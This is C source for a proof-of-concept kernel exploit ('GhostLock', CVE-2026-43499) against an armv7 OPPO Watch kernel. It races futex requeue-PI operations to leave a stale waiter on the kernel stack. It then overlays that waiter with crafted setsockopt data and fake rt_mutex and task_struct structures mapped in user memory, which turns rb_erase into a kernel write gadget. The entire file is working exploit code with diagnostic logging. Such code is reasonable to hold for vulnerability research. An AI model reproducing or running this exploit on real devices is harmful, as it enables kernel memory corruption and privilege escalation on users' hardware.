/*
 * ghost318_overlay.c - armv7 GhostLock (CVE-2026-43499) overlay test for
 * OPPO Watch OW19W2 (3.18.107).
 *
 * Trigger: futex requeue-pi -EDEADLK leaves waiter's pi_blocked_on -> stale
 * rt_mutex_waiter W on the waiter thread's kernel stack (see ghost318_probe).
 *
 * Overlay: first syscall from the waiter thread after the futex returns is
 * setsockopt(IPPROTO_IP, MCAST_JOIN_SOURCE_GROUP, 260 bytes). do_ip_setsockopt
 * copies those 260 bytes to its stack; with the layout measured from the
 * 3.18.24 msm8909w-perf vmlinux build, W sits at greqs+0x2C, so:
 *   greqs+0x48 = W->lock = fake rt_mutex (userland page, no PAN on armv7)
 *   greqs+0x4C = W->prio = 1
 *   greqs+0x2C.. = W->tree_entry zeroed (rb_erase then clears the fake tree)
 * Then SIGUSR1 to the owner thread interrupts its LOCK_PI, remove_waiter()
 * walks waiter->pi_blocked_on (W) -> fake lock -> fake waiter A ->
 * rb_erase(&A->pi_tree_entry) -> the two writes, into our own page:
 *   [T] = V          (T = F+0xF00, V = F+0xF10)
 *   [V] = T - 8
 */
#define _GNU_SOURCE
#include <errno.h>
#include <linux/futex.h>
#include <pthread.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>
#include <stdlib.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <sched.h>

static volatile uint32_t f_wait, f_pi_target, f_pi_chain;
static volatile int waiter_ready, owner_started, waiter_waiting, waiter_done;
static volatile int overlay_done;
static volatile int stop_spin;
static volatile int32_t waiter_ret = -999, requeue_ret = -999;
static volatile int32_t waiter_errno = -1, requeue_errno = -1;
static volatile int32_t owner_tid = -1, waiter_tid = -1;
static volatile int32_t overlay_ret = -999, overlay_errno = -1;

static uint8_t *fake;            /* mmap'd fake structures page */
static uint8_t greqs[260] __attribute__((aligned(8)));
static int tcp_fd = -1;
static uint32_t g_delta = 0x2c;
static uint32_t g_prio = 1;
static long g_wait_ms = 1;
static uint32_t g_ps = 0, g_pe = 0x104;
static int cpu_waiter = 1, cpu_owner = 1;

#define F(base, off) ((uint32_t)((uintptr_t)(base) + (off)))
#define FAKE_LOCK_OFF 0x000u
#define FAKE_A_OFF    0x100u   /* fake rt_mutex_waiter A */
#define FAKE_O_OFF    0x200u   /* fake task_struct O */
#define FAKE_T_OFF    0xF00u   /* write target */
#define FAKE_V_OFF    0xF10u   /* write value */

static void pin_cpu(int cpu) {
    cpu_set_t s;
    CPU_ZERO(&s);
    CPU_SET(cpu, &s);
    sched_setaffinity(0, sizeof(s), &s);
}

static long futex6(uint32_t *u, int op, uint32_t val, void *to, uint32_t *u2, uint32_t v3) {
    return syscall(__NR_futex, u, op, val, to, u2, v3);
}

static volatile int handler_spin = 0;
static int crash_mode = 0, exit_after = 0, skip_after = 0, lock_busy = 0, sched_attr_en = 0, prctl_stamp_mode = 0;
static uint8_t prctl_stamp[16] = "AAAAAAAAAAAAAAA";
static volatile unsigned long handler_spin_ctr = 0;
static void on_sigusr1(int s) {
    (void)s;
    if (handler_spin) { for (;;) { handler_spin_ctr++; __asm__ volatile("" ::: "memory"); } }
}

static void markf(const char *tag, long a, long b);

static void *waiter_thread(void *arg) {
    (void)arg;
    pin_cpu(cpu_waiter);
    waiter_tid = (int32_t)syscall(__NR_gettid);
    futex6(&f_pi_chain, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL, 0);
    waiter_ready = 1;
    while (!owner_started) { }
    waiter_waiting = 1;
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    ts.tv_nsec += g_wait_ms * 1000000L;
    while (ts.tv_nsec >= 1000000000L) { ts.tv_nsec -= 1000000000L; ts.tv_sec += 1; }
    long r2 = futex6(&f_wait, FUTEX_WAIT_REQUEUE_PI | FUTEX_PRIVATE_FLAG, 0, &ts, &f_pi_target, 0);
    waiter_errno = errno;
    waiter_ret = (int32_t)r2;
    waiter_done = 1;
    /* first syscall after the futex returns: the stack overlay */
    errno = 0;
    long or;
    if (prctl_stamp_mode)
        or = syscall(__NR_prctl, 15 /* PR_SET_NAME */, prctl_stamp, 0, 0, 0);
    else
        or = syscall(__NR_setsockopt, tcp_fd, IPPROTO_IP,
                     46 /* MCAST_JOIN_SOURCE_GROUP */,
                     greqs, (unsigned int)sizeof(greqs));
    overlay_errno = errno;
    overlay_ret = (int32_t)or;
    overlay_done = 1;
    /* keep re-arming the stack overlay: IRQs on this CPU reuse this kernel
     * stack and would otherwise clobber the overlaid W before the trigger */
    if (prctl_stamp_mode) {
        while (!stop_spin)
            syscall(__NR_prctl, 15 /* PR_SET_NAME */, prctl_stamp, 0, 0, 0);
    } else {
        while (!stop_spin)
            syscall(__NR_setsockopt, tcp_fd, IPPROTO_IP,
                    46 /* MCAST_JOIN_SOURCE_GROUP */,
                    greqs, (unsigned int)sizeof(greqs));
    }
    for (;;) sleep(1);
    return NULL;
}

static long now_ms(void) {
    struct timespec t;
    clock_gettime(CLOCK_MONOTONIC, &t);
    return t.tv_sec * 1000L + t.tv_nsec / 1000000L;
}

static void markf(const char *tag, long a, long b) {
    int fd = open("/data/data/com.termux/files/home/progress.txt", O_WRONLY | O_CREAT | O_APPEND, 0600);
    if (fd < 0) return;
    char buf[160];
    int n = snprintf(buf, sizeof(buf), "mark %s a=%ld b=%ld\n", tag, a, b);
    if (n > 0) { write(fd, buf, (size_t)n); fsync(fd); }
    close(fd);
}

static volatile int32_t owner_futex_ret = -999, owner_futex_errno = -1;
static volatile int owner_done = 0, owner_mode_timeout = 0;

static void *owner_thread(void *arg) {
    (void)arg;
    pin_cpu(cpu_owner);
    owner_tid = (int32_t)syscall(__NR_gettid);
    futex6(&f_pi_target, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL, 0);
    while (!waiter_ready) { }
    owner_started = 1;
    {
        long rr;
        if (owner_mode_timeout) {
            struct timespec ts;
            clock_gettime(CLOCK_REALTIME, &ts);
            ts.tv_nsec += 400000000L;
            if (ts.tv_nsec >= 1000000000L) { ts.tv_nsec -= 1000000000L; ts.tv_sec++; }
            rr = futex6(&f_pi_chain, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, &ts, NULL, 0);
        } else {
            rr = futex6(&f_pi_chain, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL, 0);
        }
        int e = errno;
        owner_futex_ret = (int32_t)rr; owner_futex_errno = e; owner_done = 1;
        markf("o_lockpi", rr, e);
        markf("ts_olock", now_ms(), e);
        printf("[O] chain futex ret=%ld errno=%d\n", rr, e);
    }
    for (;;) { __asm__ volatile("" ::: "memory"); }
    return NULL;
}

static void record_progress(uint32_t d, int fired) {
    int fd = open("/data/data/com.termux/files/home/progress.txt", O_WRONLY | O_CREAT | O_APPEND, 0600);
    if (fd >= 0) {
        char buf[128];
        int n = snprintf(buf, sizeof(buf), "delta=%x fired=%d waiter=%d/%d overlay=%d/%d\\n",
                         d, fired, waiter_ret, waiter_errno, overlay_ret, overlay_errno);
        write(fd, buf, n);
        fsync(fd);
        close(fd);
    }
}

static void setup_fake(void) {
    fake = mmap((void *)0x30000000, 4096, PROT_READ | PROT_WRITE,
                MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
    if (fake == MAP_FAILED) { printf("mmap fake failed errno=%d\n", errno); _exit(1); }
    memset(fake, 0, 4096);

    uint32_t L = F(fake, FAKE_LOCK_OFF);
    uint32_t A = F(fake, FAKE_A_OFF);
    uint32_t O = F(fake, FAKE_O_OFF);
    uint32_t T = F(fake, FAKE_T_OFF);
    uint32_t V = F(fake, FAKE_V_OFF);
    uint32_t pc = T - 8;

    /* fake rt_mutex at L: wait_lock=0, waiters.rb_node=A, leftmost=A, owner=0
     * owner=0 makes the chain take its !owner branch and return 0 right after
     * the dequeue/enqueue (no fake task / fakeO pi_waiters dance) */
    *(uint32_t *)(fake + FAKE_LOCK_OFF + 0x00) = lock_busy ? 0x10000u : 0;
    *(uint32_t *)(fake + FAKE_LOCK_OFF + 0x04) = A;   /* waiters.rb_node (tree_entry @A) */
    *(uint32_t *)(fake + FAKE_LOCK_OFF + 0x08) = A;   /* waiters_leftmost */
    *(uint32_t *)(fake + FAKE_LOCK_OFF + 0x0c) = 0;   /* owner */

    /* fake waiter A: pi_tree_entry @A+0x0c */
    *(uint32_t *)(fake + FAKE_A_OFF + 0x0c) = pc;     /* __rb_parent_color */
    *(uint32_t *)(fake + FAKE_A_OFF + 0x10) = V;      /* rb_right = child */
    *(uint32_t *)(fake + FAKE_A_OFF + 0x14) = 0;      /* rb_left */
    *(uint32_t *)(fake + FAKE_A_OFF + 0x18) = 0;      /* task */
    *(uint32_t *)(fake + FAKE_A_OFF + 0x1c) = L;      /* lock */
    *(uint32_t *)(fake + FAKE_A_OFF + 0x20) = 200;    /* prio */

    /* fake task O: task_struct offsets from the 3.18.107 Image disassembly
     * (rt_mutex_adjust_prio_chain: pi_lock @ +0x4b8, pi_waiters.rb_node @ +0x4bc,
     *  pi_waiters_leftmost @ +0x4c0, pi_blocked_on @ +0x4c4, prio @ +0x30,
     *  normal_prio @ +0x38, usage @ +0x08) */
    *(uint32_t *)(fake + FAKE_O_OFF + 0x008) = 0x1000; /* usage */
    /* prio/normal_prio = 0 so __rt_mutex_adjust_prio(fakeO) never calls
     * rt_mutex_setprio() on the fake task after the rb_erase writes */
    *(uint32_t *)(fake + FAKE_O_OFF + 0x030) = 0;      /* prio */
    *(uint32_t *)(fake + FAKE_O_OFF + 0x038) = 0;      /* normal_prio */
    *(uint32_t *)(fake + FAKE_O_OFF + 0x4b8) = 0;      /* pi_lock */
    *(uint32_t *)(fake + FAKE_O_OFF + 0x4bc) = 0;      /* pi_waiters.rb_node */
    *(uint32_t *)(fake + FAKE_O_OFF + 0x4c0) = 0;      /* pi_waiters_leftmost */
    *(uint32_t *)(fake + FAKE_O_OFF + 0x4c4) = 0;      /* pi_blocked_on */

    /* write target: sentinel value for main's poll; the chain's rb_erase
     * overwrites [T] with 1 (W->tree_entry.__rb_parent_color) */
    *(uint32_t *)(fake + FAKE_T_OFF) = A + 0x0c;
    /* T doubles as the rb_node the re-enqueue walks: entry->prio at T+0x20
     * must not be "less" than waiter prio (110) so enqueue goes right and
     * leaves waiters_leftmost=A */
    *(uint32_t *)(fake + FAKE_T_OFF + 0x20) = 100;

    /* greqs overlay: W at greqs+0x2c */
    memset(greqs, 0, sizeof(greqs));
    *(uint16_t *)(greqs + 4) = AF_INET;      /* gsr_group.ss_family */
    *(uint16_t *)(greqs + 132) = AF_INET;    /* gsr_source.ss_family */
    *(uint32_t *)(greqs + 8) = 0;            /* gsr_group.sin_addr = 0 -> EINVAL early */
    /* W fields (rt_mutex_waiter, 32-bit) at greqs + g_delta */
    printf("[*] delta=0x%x\n", g_delta);
    memset(greqs + g_delta, 0, 0x24);
    /* B-primitive: W->tree_entry = {pc=1 (X&~3==0), right=0, left=T}.
     * rt_mutex_dequeue's rb_erase case 1 then does [rb_left]=pc -> [T]=1 and
     * treats parent as NULL (sets root->rb_node=T), returning without touching
     * anything else. rb_insert_color sees parent [T] &= 1 -> black, done. */
    *(uint32_t *)(greqs + g_delta + 0x00) = 1;   /* W->tree.__rb_parent_color */
    *(uint32_t *)(greqs + g_delta + 0x08) = T;   /* W->tree.rb_left (erase target) */
    *(uint32_t *)(greqs + g_delta + 0x1c) = L;   /* W->lock */
    *(uint32_t *)(greqs + g_delta + 0x20) = g_prio;   /* W->prio (1 = != 120) */
    /* re-assert greqs fields the kernel reads, in case the pattern overlapped them */
    *(uint16_t *)(greqs + 4) = AF_INET;
    *(uint16_t *)(greqs + 132) = AF_INET;
    *(uint32_t *)(greqs + 8) = 0;
    printf("[*] greqs[4]=%u greqs[132]=%u greqs[8]=%u\n",
           *(uint16_t *)(greqs + 4), *(uint16_t *)(greqs + 132), *(uint32_t *)(greqs + 8));
    if (crash_mode) {
        uint32_t s = g_ps, e = g_pe;
        if (s > sizeof(greqs)) s = (uint32_t)sizeof(greqs);
        if (e > sizeof(greqs)) e = (uint32_t)sizeof(greqs);
        if (e > s) memset(greqs + s, 0x01, e - s);
        printf("[*] crash-mode poison [0x%x,0x%x)\n", s, e);
    }
    printf("[*] fake page=%p L=%08x A=%08x O=%08x T=%08x V=%08x pc=%08x\n",
           (void *)fake, L, A, O, T, V, pc);
}

int main(int argc, char **argv) {
    setbuf(stdout, NULL);
    if (argc > 1) g_delta = (uint32_t)strtoul(argv[1], NULL, 16);
    if (argc > 2) g_prio = (uint32_t)strtoul(argv[2], NULL, 10);
    if (argc > 3) {
        for (const char *q = argv[3]; *q; q++) {
            if (*q == 't') owner_mode_timeout = 1;
            if (*q == 'h') handler_spin = 1;
            if (*q == 'x') crash_mode = 1;
            if (*q == 'e') exit_after = 1;
            if (*q == 's') skip_after = 1;
            if (*q == 'l') lock_busy = 1;
            if (*q == 'a') sched_attr_en = 1;
            if (*q == 'p') prctl_stamp_mode = 1;
        }
    }
    if (argc > 5) g_wait_ms = strtol(argv[5], NULL, 10);
    if (argc > 6) g_ps = (uint32_t)strtoul(argv[6], NULL, 16);
    if (argc > 7) g_pe = (uint32_t)strtoul(argv[7], NULL, 16);
    if (argc > 4 && strlen(argv[4]) >= 2) {
        cpu_waiter = argv[4][0] - '0';
        cpu_owner = argv[4][1] - '0';
    }
    pin_cpu(0);
    setup_fake();

    tcp_fd = (int)syscall(__NR_socket, AF_INET, SOCK_STREAM, 0);
    printf("[*] tcp_fd=%d\n", tcp_fd);
    if (tcp_fd < 0) return 1;

    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = on_sigusr1;
    sigemptyset(&sa.sa_mask);
    sigaction(SIGUSR1, &sa, NULL);

    pthread_t thw, tho;
    pthread_create(&thw, NULL, waiter_thread, NULL);
    pthread_create(&tho, NULL, owner_thread, NULL);
    while (!waiter_waiting) { }
    while (!owner_started) { }
    markf("ts_o0", now_ms(), 0);
    while (!(f_pi_chain & 0x80000000u)) { }
    markf("ts_bit", now_ms(), 0);
    {
        int spins = 0;
        for (;;) {
            errno = 0;
            long pr = futex6(&f_wait, FUTEX_WAKE | FUTEX_PRIVATE_FLAG, 1, NULL, NULL, 0);
            if (pr < 0 && errno == EINVAL) break;
            if (++spins > 2000000) { printf("[M] probe timeout\n"); return 0; }
        }
        markf("m_probe", spins, now_ms());
    }
    errno = 0;
    requeue_ret = (int32_t)futex6(&f_wait, FUTEX_CMP_REQUEUE_PI | FUTEX_PRIVATE_FLAG,
                                  1, (void *)1, &f_pi_target, 0);
    requeue_errno = errno;
    markf("m_req", requeue_ret, requeue_errno);
    markf("ts_req", now_ms(), 0);
    printf("[M] CMP_REQUEUE_PI ret=%d errno=%d\n", requeue_ret, requeue_errno);
    if (requeue_errno != 35) { printf("[M] no EDEADLK\n"); return 0; }
    while (!overlay_done) { }
    markf("w_ovl", overlay_ret, overlay_errno);
    if (owner_mode_timeout) {
        uint32_t Tv = F(fake, FAKE_V_OFF);
        uint32_t T0v = F(fake, FAKE_A_OFF) + 0x0c;
        int s_lw = 0, s_ou = 0, s_op = 0, s_t = 0;
        markf("t_wait", owner_tid, 0);
        long twms = now_ms();
        markf("ts_tw", twms, 0);
        for (int i = 0; i < 4000 && !owner_done; i++) {
            usleep(1000);
            {
                uint32_t lw = *(volatile uint32_t *)(fake + FAKE_LOCK_OFF + 0);
                uint32_t ow = *(volatile uint32_t *)(fake + FAKE_O_OFF + 8);
                uint32_t pb = *(volatile uint32_t *)(fake + FAKE_O_OFF + 0x4bc);
                uint32_t tvv = *(volatile uint32_t *)(fake + FAKE_T_OFF);
                if (!s_lw && lw != 0) { s_lw = 1; markf("S_Llock", lw, *(volatile uint32_t *)(fake + FAKE_LOCK_OFF + 4)); }
                if (!s_ou && ow != 0x1000) { s_ou = 1; markf("S_Ousage", ow, pb); }
                if (!s_op && pb != 0) { s_op = 1; markf("S_Opiw", pb, *(volatile uint32_t *)(fake + FAKE_O_OFF + 0x4c0)); }
                if (!s_t && tvv != T0v) { s_t = 1; markf("S_Tchg", tvv, *(volatile uint32_t *)(fake + FAKE_V_OFF)); }
            }
            if (i == 100 && sched_attr_en) {
                struct {
                    uint32_t size, sched_policy;
                    uint64_t sched_flags;
                    int32_t sched_nice;
                    uint32_t sched_priority;
                    uint64_t sched_runtime, sched_deadline, sched_period;
                } attr;
                memset(&attr, 0, sizeof(attr));
                attr.size = 48;
                attr.sched_policy = 0;
                attr.sched_nice = -20;
                errno = 0;
                int sr = (int)syscall(380, (pid_t)waiter_tid, &attr, 0);
                int se = errno;
                printf("[M] sched_setattr(waiter, nice=-20) ret=%d errno=%d\n", sr, se);
                markf("schedattr", sr, se);
            }
            if ((i % 10) == 0) markf("ts_t", i, now_ms() - twms);
            if ((i % 50) == 0) {
                uint32_t tv = *(volatile uint32_t *)(fake + FAKE_T_OFF);
                if (tv == Tv) {
                    markf("T_is_V", (long)tv, *(volatile uint32_t *)(fake + FAKE_V_OFF));
                } else if (i > 0) {
                    markf("tick", (long)tv, *(volatile uint32_t *)(fake + FAKE_LOCK_OFF + 4));
                    markf("tickO", *(volatile uint32_t *)(fake + FAKE_O_OFF + 8),
                          *(volatile uint32_t *)(fake + FAKE_O_OFF + 0x4bc));
                }
            }
        }
        markf("t_done", owner_futex_ret, owner_futex_errno);
    } else {
        markf("pre_tgkill", overlay_ret, overlay_errno);
        if (skip_after) {   /* skip: no word write, no tgkill */
            sleep(3);
            markf("skip_ok", *(volatile uint32_t *)(fake + FAKE_T_OFF), 0);
            for (;;) sleep(1);
        }
        /* The signal makes owner's FUTEX_LOCK_PI return -ERESTARTNOINTR, so after the
         * handler it re-executes; that restart would walk the chain again through
         * waiter_thread->pi_blocked_on (still the stale stack waiter W, by now
         * overwritten by the restarted syscall's own frames). Make the restarted
         * futex_lock_pi_atomic() see our own TID and bail out with -EDEADLK first. */
        f_pi_chain = (uint32_t)owner_tid | 0x80000000u;
        errno = 0;
        int k = (int)syscall(__NR_tgkill, getpid(), (pid_t)owner_tid, SIGUSR1);
        markf("post_tgkill", k, errno);
        printf("[M] tgkill ret=%d errno=%d waiter_ret=%d/%d overlay=%d/%d\n",
               k, errno, waiter_ret, waiter_errno, overlay_ret, overlay_errno);
    }

    uint32_t T = F(fake, FAKE_T_OFF);
    uint32_t V = F(fake, FAKE_V_OFF);
    uint32_t pc = T - 8;

    /* owner thread only runs after the next 10ms tick (HZ=100, CPU1 busy-spun) */
    int poll_i = 0;
    for (; poll_i < 1000 && *(volatile uint32_t *)(fake + FAKE_T_OFF) != 1; poll_i++)
        usleep(1000);
    markf("polled", poll_i, *(volatile uint32_t *)(fake + FAKE_T_OFF));
    usleep(20000);
    {
        int pol = sched_getscheduler((pid_t)waiter_tid);
        struct sched_param sp;
        memset(&sp, 0, sizeof(sp));
        int gpr = sched_getparam((pid_t)waiter_tid, &sp);
        printf("[M] waiter sched: policy=%d prio=%d (getparam=%d errno=%d)\n",
               pol, sp.sched_priority, gpr, errno);
        markf("wsched", pol, sp.sched_priority);
        {
            char path[64], buf[512];
            snprintf(path, sizeof(path), "/proc/%d/stat", (int)waiter_tid);
            int fd = open(path, O_RDONLY);
            long pr = -1, ni = -1;
            if (fd >= 0) {
                int n = (int)read(fd, buf, sizeof(buf) - 1);
                close(fd);
                if (n > 0) {
                    buf[n] = 0;
                    char *rp = strrchr(buf, ')');
                    if (rp) {
                        char *save = NULL;
                        int f = 3;
                        for (char *tok = strtok_r(rp + 1, " \n", &save); tok;
                             tok = strtok_r(NULL, " \n", &save), f++) {
                            if (f == 18) pr = strtol(tok, NULL, 10);
                            if (f == 19) ni = strtol(tok, NULL, 10);
                        }
                    }
                }
            }
            printf("[M] waiter /proc stat: priority=%ld nice=%ld\n", pr, ni);
            markf("wprio", pr, ni);
        }
    }

    printf("[M] after:  [T]=%08x [V]=%08x (want [T]=%08x [V]=%08x)\n",
           *(volatile uint32_t *)(fake + FAKE_T_OFF),
           *(volatile uint32_t *)(fake + FAKE_V_OFF), V, pc);
    printf("[M] fake: L.wait_lock=%08x L.waiters=%08x L.leftmost=%08x L.owner=%08x A.pi.pc=%08x A.pi.r=%08x A.pi.l=%08x\n",
           *(volatile uint32_t *)(fake + FAKE_LOCK_OFF + 0),
           *(volatile uint32_t *)(fake + FAKE_LOCK_OFF + 4),
           *(volatile uint32_t *)(fake + FAKE_LOCK_OFF + 8),
           *(volatile uint32_t *)(fake + FAKE_LOCK_OFF + 12),
           *(volatile uint32_t *)(fake + FAKE_A_OFF + 0x0c),
           *(volatile uint32_t *)(fake + FAKE_A_OFF + 0x10),
           *(volatile uint32_t *)(fake + FAKE_A_OFF + 0x14));
    printf("[M] O: usage=%08x prio=%d nprio=%d pi_lock=%08x pi_waiters=%08x leftmost=%08x blocked=%08x\n",
           *(volatile uint32_t *)(fake + FAKE_O_OFF + 0x008),
           (int)*(volatile uint32_t *)(fake + FAKE_O_OFF + 0x030),
           (int)*(volatile uint32_t *)(fake + FAKE_O_OFF + 0x038),
           *(volatile uint32_t *)(fake + FAKE_O_OFF + 0x4b8),
           *(volatile uint32_t *)(fake + FAKE_O_OFF + 0x4bc),
           *(volatile uint32_t *)(fake + FAKE_O_OFF + 0x4c0),
           *(volatile uint32_t *)(fake + FAKE_O_OFF + 0x4c4));
    printf("[M] hspin=%lu owner_done=%d owner_ret=%d/%d gprio=%u\n",
           handler_spin_ctr, owner_done, owner_futex_ret, owner_futex_errno, g_prio);
    printf("[M] verdict: %s\n",
           (*(volatile uint32_t *)(fake + FAKE_T_OFF) == 1)
               ? "WRITE GADGET FIRED (B: [T]=1)"
               : "no write (offset/layout mismatch?)");
    record_progress(g_delta, (*(volatile uint32_t *)(fake + FAKE_T_OFF) == 1));
    markf("verdict", *(volatile uint32_t *)(fake + FAKE_T_OFF), *(volatile uint32_t *)(fake + FAKE_V_OFF));
    if (exit_after) _exit(0);
    /* keep waiter thread spinning: W lives in its kernel stack and pi_blocked_on
     * still points there; its next syscall would zero the ghost */
    for (;;) sleep(1);
    return 0;
}


















